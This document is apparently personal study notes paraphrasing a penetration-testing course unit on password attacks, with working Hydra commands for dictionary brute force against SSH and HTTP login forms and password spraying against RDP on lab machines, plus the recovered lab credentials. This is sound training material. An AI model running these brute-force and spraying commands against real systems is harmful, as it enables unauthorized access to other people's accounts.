# Module 16 Password Attacks — original study notes (16.1)

Source: OffSec PEN-200 portal, paraphrased for private gap analysis. Not OffSec verbatim republication.
URL: https://portal.offsec.com/courses/pen-200-44065/learning/password-attacks-44959/password-attacks-45022
Captured: 2026-12-07

## Module 16 TOC
- 16.1 Attacking network services logins — 16.1.1 SSH, 16.1.2 RDP, 16.1.3 HTTP POST login form
- 16.2 Password cracking fundamentals — 16.2.1–16.2.5
- 16.3 Working with password hashes — 16.3.1–16.3.5
- 16.4 Wrapping up

## 16.1 Attacking network services logins
Objectives: Attack SSH and RDP logins; Attack HTTP POST login forms.

Concepts: Public SSH/RDP/VNC/web logins hit quickly. Brute force vs dictionary (this unit = dictionary). Username style hints naming. No usernames → enum or builtins (root/Administrator). Password spraying = one password × many users. Legal use of leak DBs only. Noise/lockout (~3 fails); enum defenses first. Lab auth attacks should finish &lt;~3 min. Labs: BRUTE VM#1, BRUTE2 VM#2.

### 16.1.1 SSH
Hydra + rockyou (~14M). Lab BRUTE 192.168.50.201 SSH :2222 user george.
```
sudo nmap -sV -p 2222 192.168.50.201
cd /usr/share/wordlists/ && sudo gzip -d rockyou.txt.gz
hydra -l george -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://192.168.50.201
```
Result: george / chocolate. OpenSSH 8.2p1 Ubuntu.

### 16.1.2 RDP
Spray one password across usernames on BRUTE2 192.168.50.202 :3389. Password SuperS3cure1337#. List dirb/others/names.txt; append daniel+justin.
```
echo -e "daniel\njustin" | sudo tee -a /usr/share/wordlists/dirb/others/names.txt
hydra -L .../names.txt -p "SuperS3cure1337#" rdp://192.168.50.202
```
Hits: daniel, justin. freerdp ERROR after hits can appear. Shut down BRUTE before BRUTE2. Don't spray where lockout exists.

### 16.1.3 HTTP POST login form
TinyFileManager :80 on BRUTE. Defaults admin/user; attack user with rockyou. Burp: fm_usr/fm_pwd; fail string "Login failed…".
```
hydra -l user -P rockyou.txt 192.168.50.201 http-post-form "/index.php:fm_usr=user&fm_pwd=^PASS^:Login failed. Invalid"
```
Success: user / 121212. WAF/fail2ban can stop; often no lockout → effective but noisy.
